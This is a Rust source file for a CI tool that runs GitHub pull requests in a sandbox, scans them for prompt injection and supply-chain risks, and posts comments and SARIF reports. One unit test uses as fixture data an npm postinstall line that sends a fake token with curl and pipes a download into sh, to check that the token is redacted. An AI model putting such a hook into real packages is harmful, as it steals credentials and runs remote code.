//! `airgap verify-pr` for CI, including the GitHub Action entry point.

use std::sync::Arc;

use anyhow::{bail, ensure, Context, Result};
use reqwest::{Client, Method};
use serde_json::{json, Value};

use crate::{
    config::{validate_timeout, Config},
    gmi::{http_client, maas::Maas, response_json},
    tools::pr::{self, parse_pr_target, PrTarget, PrVerifyRequest},
};

pub const HELP: &str = "Usage: airgap verify-pr --repo OWNER/REPO --pr NUMBER [options]\n\nVerifies one GitHub pull request using the configured backend and prints the result card.\n\n  --test-command CMD   Run CMD instead of the detected test suite\n  --build-command CMD  Run CMD before the tests\n  --image IMAGE        Container image override\n  --timeout SECS       Execution timeout (1..=1800)\n  --receipt-out PATH   Write the evidence receipt JSON to PATH\n  --sarif-out PATH     Write the findings as SARIF 2.1.0 to PATH\n  --no-comment         Do not post or update the PR comment\n  --no-fail            Exit 0 even when the PR is not verified\n\nAIRGAP_SANDBOX_BACKEND selects the sandbox; with exactly one provider key set, that\nprovider is used. AIRGAP_SANDBOX_BACKEND=docker runs the PR in a local Docker container\nwith no key. GMI_MAAS_API_KEY (optional) adds a model scan of the PR text, and\nGITHUB_TOKEN (or GH_TOKEN) posts the comment. A local container is not a VM:
it shares this machine's kernel.\nThe command exits 1 when the PR is not verified, or 2 when the call itself fails.";

const GITHUB_API_BASE: &str = "https://api.github.com";
const COMMENT_MARKER: &str = "<!-- airgap-verify -->";
/// GitHub caps comment bodies at 65536 characters.
const MAX_COMMENT_BYTES: usize = 60_000;
const MAX_COMMENT_PAGES: usize = 3;

struct Options {
    repo: String,
    pr: u64,
    test_command: Option<String>,
    build_command: Option<String>,
    image: Option<String>,
    timeout: Option<u64>,
    receipt_out: Option<String>,
    sarif_out: Option<String>,
    comment: bool,
    fail: bool,
}

/// Exit code when the call itself fails, as opposed to a PR that is not verified.
const CALL_FAILED: i32 = 2;

pub async fn run(args: &[String]) -> Result<i32> {
    if args.iter().any(|arg| arg == "--help" || arg == "-h") {
        println!("{HELP}");
        return Ok(0);
    }
    let options = match parse(args) {
        Ok(options) => options,
        Err(error) => {
            eprintln!("{}", call_failure_message(None, &error));
            return Ok(CALL_FAILED);
        }
    };
    let pr = format!("{}#{}", options.repo, options.pr);
    match verify(options).await {
        Ok(code) => Ok(code),
        Err(error) => {
            eprintln!("{}", call_failure_message(Some(&pr), &error));
            Ok(CALL_FAILED)
        }
    }
}

/// Names the PR unless the error chain already does.
fn call_failure_message(pr: Option<&str>, error: &anyhow::Error) -> String {
    let detail = format!("{error:#}");
    match pr {
        Some(pr) if !detail.contains(pr) => format!("airgap verify-pr {pr}: {detail}"),
        _ => format!("airgap verify-pr: {detail}"),
    }
}

async fn verify(options: Options) -> Result<i32> {
    let config = Config::discover()?;
    config.compute_ready()?;
    let client = http_client()?;
    let config = Arc::new(config);
    let agentbox = crate::gmi::agentbox::AgentBox::new(client.clone(), config.clone());
    let maas = Maas::new(client.clone(), config.clone());
    let request = PrVerifyRequest {
        repo: Some(options.repo),
        pr_number: Some(options.pr),
        test_command: options.test_command,
        build_command: options.build_command,
        image: options.image,
        timeout_secs: options.timeout,
        ..Default::default()
    };
    let target = parse_pr_target(&request)?;
    let audit = crate::audit_log::Run::sandbox(
        "verify-pr",
        request.test_command.as_deref(),
        None,
        request.network.as_ref(),
    )
    .cli();
    let started = std::time::Instant::now();
    let verified = tokio::select! {
        result = pr::verify_pr(
            &client,
            config.github_token.as_deref(),
            &agentbox,
            &maas,
            &config.model,
            config.timeout_seconds,
            request,
        ) => result,
        _ = interrupted() => {
            Err(anyhow::anyhow!("interrupted; the sandbox was deleted"))
        }
    };
    // Waits for the remote VM to be deleted, including after Ctrl-C or a cancelled job.
    agentbox.shutdown().await;
    let value = verified
        .as_ref()
        .map(|result| serde_json::to_value(result).unwrap_or_default());
    crate::audit_log::record(
        &audit,
        &config,
        value.as_ref().map_err(|error| *error),
        u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX),
    );
    let result = verified?;
    if let Some(path) = options.receipt_out.as_deref() {
        let json = serde_json::to_string_pretty(&result.evidence_receipt)
            .context("cannot serialize evidence receipt")?;
        std::fs::write(path, format!("{json}\n"))
            .with_context(|| format!("cannot write evidence receipt to {path}"))?;
    }
    if let Some(path) = options.sarif_out.as_deref() {
        let json = serde_json::to_string_pretty(&sarif(&sarif_findings(&result)))
            .context("cannot serialize SARIF")?;
        std::fs::write(path, format!("{json}\n"))
            .with_context(|| format!("cannot write SARIF to {path}"))?;
    }
    println!("{}", result.pr_comment_markdown);
    if options.comment {
        let token = config.github_token.as_deref().context(
            "set GITHUB_TOKEN (the action's github-token input) to comment, or rerun with --no-comment",
        )?;
        upsert_comment(
            &client,
            GITHUB_API_BASE,
            token,
            &target,
            &result.pr_comment_markdown,
        )
        .await?;
    }
    Ok(if options.fail && !result.verified {
        1
    } else {
        0
    })
}

fn parse(args: &[String]) -> Result<Options> {
    let mut repo = None;
    let mut pr = None;
    let mut test_command = None;
    let mut build_command = None;
    let mut image = None;
    let mut timeout = None;
    let mut receipt_out = None;
    let mut sarif_out = None;
    let mut comment = true;
    let mut fail = true;
    let mut index = 0;
    while index < args.len() {
        match args[index].as_str() {
            "--repo" => {
                repo = Some(next(args, index)?);
                index += 2;
            }
            "--pr" => {
                pr = Some(
                    next(args, index)?
                        .parse()
                        .context("--pr must be a positive number")?,
                );
                index += 2;
            }
            "--test-command" => {
                test_command = Some(next(args, index)?);
                index += 2;
            }
            "--build-command" => {
                build_command = Some(next(args, index)?);
                index += 2;
            }
            "--image" => {
                image = Some(next(args, index)?);
                index += 2;
            }
            "--timeout" => {
                let seconds: u64 = next(args, index)?
                    .parse()
                    .context("--timeout must be a number")?;
                validate_timeout(seconds)?;
                timeout = Some(seconds);
                index += 2;
            }
            "--comment" => {
                comment = true;
                index += 1;
            }
            "--no-comment" => {
                comment = false;
                index += 1;
            }
            "--receipt-out" => {
                receipt_out = Some(next(args, index)?);
                index += 2;
            }
            "--sarif-out" => {
                sarif_out = Some(next(args, index)?);
                index += 2;
            }
            "--no-fail" => {
                fail = false;
                index += 1;
            }
            other => bail!("unknown argument '{other}'; run airgap verify-pr --help"),
        }
    }
    Ok(Options {
        repo: repo.context("--repo is required")?,
        pr: pr.context("--pr is required")?,
        test_command,
        build_command,
        image,
        timeout,
        receipt_out,
        sarif_out,
        comment,
        fail,
    })
}

fn next(args: &[String], index: usize) -> Result<String> {
    args.get(index + 1)
        .cloned()
        .with_context(|| format!("{} needs a value", args[index]))
}

/// Creates the marker comment or updates the one an earlier run left behind.
pub async fn upsert_comment(
    client: &Client,
    api_base: &str,
    token: &str,
    target: &PrTarget,
    markdown: &str,
) -> Result<()> {
    let body = comment_body(markdown);
    let login = authenticated_login(client, api_base, token).await?;
    let mut existing = None;
    for page in 1..=MAX_COMMENT_PAGES {
        let url = api_url(
            api_base,
            &format!(
                "repos/{}/{}/issues/{}/comments?per_page=100&page={page}",
                target.owner, target.repo, target.number
            ),
        );
        let comments = github_json(client, &url, token, "GitHub GET issue comments").await?;
        let comments = comments
            .as_array()
            .context("GitHub GET issue comments: response is not a list")?;
        existing = comments
            .iter()
            .find(|comment| {
                comment["body"]
                    .as_str()
                    .is_some_and(|text| text.contains(COMMENT_MARKER))
                    && owns(comment, login.as_deref())
            })
            .and_then(|comment| comment["id"].as_u64());
        if existing.is_some() || comments.len() < 100 {
            break;
        }
    }
    match existing {
        Some(id) => {
            let url = api_url(
                api_base,
                &format!(
                    "repos/{}/{}/issues/comments/{id}",
                    target.owner, target.repo
                ),
            );
            github_write(client, Method::PATCH, &url, token, &body).await
        }
        None => {
            let url = api_url(
                api_base,
                &format!(
                    "repos/{}/{}/issues/{}/comments",
                    target.owner, target.repo, target.number
                ),
            );
            github_write(client, Method::POST, &url, token, &body).await
        }
    }
}

/// Resolves on Ctrl-C, or on SIGTERM, which is what a cancelled Actions job sends.
async fn interrupted() {
    #[cfg(unix)]
    {
        if let Ok(mut terminate) =
            tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())
        {
            tokio::select! {
                _ = tokio::signal::ctrl_c() => {},
                _ = terminate.recv() => {},
            }
            return;
        }
    }
    let _ = tokio::signal::ctrl_c().await;
}

/// True when the comment belongs to the token's own actor, so a marker another
/// participant copied into their comment is never overwritten.
fn owns(comment: &Value, login: Option<&str>) -> bool {
    match login {
        Some(login) => comment["user"]["login"].as_str() == Some(login),
        // Installation tokens cannot read `/user`; their comments are bot-authored.
        None => comment["user"]["type"].as_str() == Some("Bot"),
    }
}

/// Login of the token's actor, or `None` for an installation token, which gets
/// 403 from `/user`.
async fn authenticated_login(
    client: &Client,
    api_base: &str,
    token: &str,
) -> Result<Option<String>> {
    let url = api_url(api_base, "user");
    let response = client
        .get(&url)
        .bearer_auth(token)
        .header("accept", "application/vnd.github+json")
        .header("x-github-api-version", "2022-11-28")
        .send()
        .await
        .map_err(|_| anyhow::anyhow!("GitHub GET user: network request failed"))?;
    if response.status() == reqwest::StatusCode::FORBIDDEN {
        return Ok(None);
    }
    let actor = response_json(response, "GitHub GET user").await?;
    Ok(actor["login"].as_str().map(str::to_owned))
}

fn comment_body(markdown: &str) -> String {
    let mut body = format!("{COMMENT_MARKER}\n{markdown}");
    if body.len() > MAX_COMMENT_BYTES {
        let mut cut = MAX_COMMENT_BYTES;
        while !body.is_char_boundary(cut) {
            cut -= 1;
        }
        body.truncate(cut);
        body.push_str("\n\n_Comment truncated; see the workflow log for the full result._");
    }
    body
}

fn api_url(base: &str, path: &str) -> String {
    format!("{}/{path}", base.trim_end_matches('/'))
}

async fn github_json(client: &Client, url: &str, token: &str, operation: &str) -> Result<Value> {
    let response = client
        .get(url)
        .bearer_auth(token)
        .header("accept", "application/vnd.github+json")
        .header("x-github-api-version", "2022-11-28")
        .send()
        .await
        .map_err(|_| anyhow::anyhow!("{operation}: network request failed"))?;
    response_json(response, operation).await
}

async fn github_write(
    client: &Client,
    method: Method,
    url: &str,
    token: &str,
    body: &str,
) -> Result<()> {
    let operation = if method == Method::POST {
        "GitHub POST issue comment"
    } else {
        "GitHub PATCH issue comment"
    };
    let response = client
        .request(method, url)
        .bearer_auth(token)
        .header("accept", "application/vnd.github+json")
        .header("x-github-api-version", "2022-11-28")
        .json(&json!({ "body": body }))
        .send()
        .await
        .map_err(|_| anyhow::anyhow!("{operation}: network request failed"))?;
    ensure!(
        response.status().is_success(),
        "{operation} returned HTTP {}",
        response.status().as_u16()
    );
    Ok(())
}

/// One SARIF result. Findings that are not tied to a file (PR text, test runs) use a
/// synthetic `airgap/pull/N` location, because GitHub code scanning requires one.
pub struct SarifFinding {
    pub rule: &'static str,
    pub level: &'static str,
    pub message: String,
    pub uri: String,
}

const SARIF_RULES: [(&str, &str); 6] = [
    (
        "airgap/prompt-injection",
        "Prompt injection in pull request text",
    ),
    ("airgap/supply-chain", "Risky dependency manifest entry"),
    (
        "airgap/advisory",
        "Published advisory for a pinned dependency",
    ),
    ("airgap/blocked", "Pull request blocked before it ran"),
    (
        "airgap/tests-failed",
        "Build or tests failed in the sandbox",
    ),
    ("airgap/tests-unconfirmed", "Test result not confirmed"),
];

pub fn sarif_findings(result: &pr::PrVerifyResult) -> Vec<SarifFinding> {
    use crate::tools::injection::ThreatLevel;
    let pull = format!("airgap/pull/{}", result.pr.number);
    let manifest = result
        .audited_manifests
        .first()
        .cloned()
        .unwrap_or_else(|| pull.clone());
    let mut findings = Vec::new();
    if matches!(
        result.injection_scan.threat_level,
        ThreatLevel::Suspicious | ThreatLevel::Malicious
    ) {
        let level = if result.injection_scan.threat_level == ThreatLevel::Malicious {
            "error"
        } else {
            "warning"
        };
        for message in &result.injection_scan.findings {
            findings.push(SarifFinding {
                rule: "airgap/prompt-injection",
                level,
                message: message.clone(),
                uri: pull.clone(),
            });
        }
    }
    for message in &result.supply_audit.flagged_scripts {
        findings.push(SarifFinding {
            rule: "airgap/supply-chain",
            level: "warning",
            message: message.clone(),
            uri: manifest.clone(),
        });
    }
    for advisory in &result.supply_audit.advisories {
        findings.push(SarifFinding {
            rule: "airgap/advisory",
            level: "error",
            message: format!(
                "{} {}@{} ({}): {} severity",
                advisory.ecosystem,
                advisory.package,
                advisory.version,
                advisory.id,
                advisory.severity
            ),
            uri: manifest.clone(),
        });
    }
    if let Some(reason) = &result.blocked_reason {
        findings.push(SarifFinding {
            rule: "airgap/blocked",
            level: "error",
            message: reason.clone(),
            uri: pull.clone(),
        });
    }
    if result.status == pr::PrStatus::Unconfirmed {
        findings.push(SarifFinding {
            rule: "airgap/tests-unconfirmed",
            level: "warning",
            message: result
                .failure_reason
                .clone()
                .unwrap_or_else(|| "Test result not confirmed".into()),
            uri: pull,
        });
    } else if result.status == pr::PrStatus::Failed {
        findings.push(SarifFinding {
            rule: "airgap/tests-failed",
            level: "error",
            message: match result.tests_failed {
                Some(failed) if failed > 0 => format!("{failed} test(s) failed in the sandbox"),
                _ => "the build or test command failed in the sandbox".into(),
            },
            uri: pull,
        });
    }
    findings
}

/// A minimal SARIF 2.1.0 log for GitHub code scanning.
pub fn sarif(findings: &[SarifFinding]) -> Value {
    use sha2::{Digest, Sha256};
    let rules: Vec<Value> = SARIF_RULES
        .iter()
        .map(|(id, text)| json!({"id": id, "shortDescription": {"text": text}}))
        .collect();
    let results: Vec<Value> = findings
        .iter()
        .map(|finding| {
            let digest = Sha256::digest(
                format!("{}\n{}\n{}", finding.rule, finding.uri, finding.message).as_bytes(),
            );
            let fingerprint: String = digest.into_iter().map(|b| format!("{b:02x}")).collect();
            json!({
                "ruleId": finding.rule,
                "level": finding.level,
                "message": {"text": crate::tools::secrets::redact(&finding.message).sanitized_text},
                "locations": [{"physicalLocation": {"artifactLocation": {"uri": finding.uri}}}],
                "partialFingerprints": {"airgapFinding/v1": fingerprint},
            })
        })
        .collect();
    json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {
                "name": "airgap",
                "version": env!("CARGO_PKG_VERSION"),
                "informationUri": "https://github.com/dhruvil-codes/airgap",
                "rules": rules,
            }},
            "results": results,
        }],
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_required_and_optional_arguments() {
        let args = vec![
            "--repo".into(),
            "owner/repo".into(),
            "--pr".into(),
            "7".into(),
            "--test-command".into(),
            "cargo test".into(),
            "--no-comment".into(),
            "--no-fail".into(),
        ];
        let options = parse(&args).unwrap();
        assert_eq!(options.repo, "owner/repo");
        assert_eq!(options.pr, 7);
        assert_eq!(options.test_command.as_deref(), Some("cargo test"));
        assert!(!options.comment);
        assert!(!options.fail);
        assert_eq!(options.receipt_out, None);
        let with_receipt = parse(&[
            "--repo".into(),
            "owner/repo".into(),
            "--pr".into(),
            "7".into(),
            "--receipt-out".into(),
            "receipt.json".into(),
        ])
        .unwrap();
        assert_eq!(with_receipt.receipt_out.as_deref(), Some("receipt.json"));
        assert_eq!(with_receipt.sarif_out, None);
        let with_sarif = parse(&[
            "--repo".into(),
            "owner/repo".into(),
            "--pr".into(),
            "7".into(),
            "--sarif-out".into(),
            "airgap.sarif".into(),
        ])
        .unwrap();
        assert_eq!(with_sarif.sarif_out.as_deref(), Some("airgap.sarif"));
        assert!(parse(&[
            "--repo".into(),
            "o/r".into(),
            "--pr".into(),
            "1".into(),
            "--sarif-out".into()
        ])
        .is_err());
        assert!(parse(&["--repo".into()]).is_err());
        assert!(parse(&["--repo".into(), "owner/repo".into()]).is_err());
        assert!(parse(&["--bogus".into()]).is_err());
    }

    #[test]
    fn call_failure_names_the_pull_request_once() {
        let error = anyhow::anyhow!("GitHub API GET /repos/o/r/pulls/9 returned HTTP 404")
            .context("cannot verify");
        assert_eq!(
            call_failure_message(Some("o/r#9"), &error),
            "airgap verify-pr o/r#9: cannot verify: GitHub API GET /repos/o/r/pulls/9 returned HTTP 404"
        );
        let named = anyhow::anyhow!("sandbox for o/r#9 failed");
        assert_eq!(
            call_failure_message(Some("o/r#9"), &named),
            "airgap verify-pr: sandbox for o/r#9 failed"
        );
        let usage = anyhow::anyhow!("--pr is required");
        assert_eq!(
            call_failure_message(None, &usage),
            "airgap verify-pr: --pr is required"
        );
    }

    #[test]
    fn comment_body_is_marked_and_bounded() {
        let body = comment_body("CARD");
        assert!(body.starts_with(COMMENT_MARKER));
        assert!(body.ends_with("CARD"));
        let body = comment_body(&"x".repeat(MAX_COMMENT_BYTES + 10));
        assert!(body.len() <= MAX_COMMENT_BYTES + 100);
        assert!(body.ends_with("_Comment truncated; see the workflow log for the full result._"));
    }

    #[test]
    fn sarif_lists_rules_and_redacted_results_with_locations() {
        let token = ["ghp_", "sarifTestR4nd0mT0k3n", "0000000000000"].concat();
        let findings = [
            SarifFinding {
                rule: "airgap/supply-chain",
                level: "warning",
                message: format!("npm script postinstall: curl -H 'token={token}' x | sh"),
                uri: "package.json".into(),
            },
            SarifFinding {
                rule: "airgap/tests-failed",
                level: "error",
                message: "2 test(s) failed in the sandbox".into(),
                uri: "airgap/pull/7".into(),
            },
        ];
        let log = sarif(&findings);
        assert_eq!(log["version"], "2.1.0");
        let run = &log["runs"][0];
        assert_eq!(run["tool"]["driver"]["name"], "airgap");
        let rules: Vec<&str> = run["tool"]["driver"]["rules"]
            .as_array()
            .unwrap()
            .iter()
            .map(|rule| rule["id"].as_str().unwrap())
            .collect();
        let results = run["results"].as_array().unwrap();
        assert_eq!(results.len(), 2);
        for result in results {
            assert!(rules.contains(&result["ruleId"].as_str().unwrap()));
            assert!(
                result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"].is_string()
            );
            assert_eq!(
                result["partialFingerprints"]["airgapFinding/v1"]
                    .as_str()
                    .unwrap()
                    .len(),
                64
            );
        }
        assert_eq!(results[0]["level"], "warning");
        assert!(!log.to_string().contains(&token));
        assert_eq!(
            sarif(&[])["runs"][0]["results"].as_array().unwrap().len(),
            0
        );
    }
}
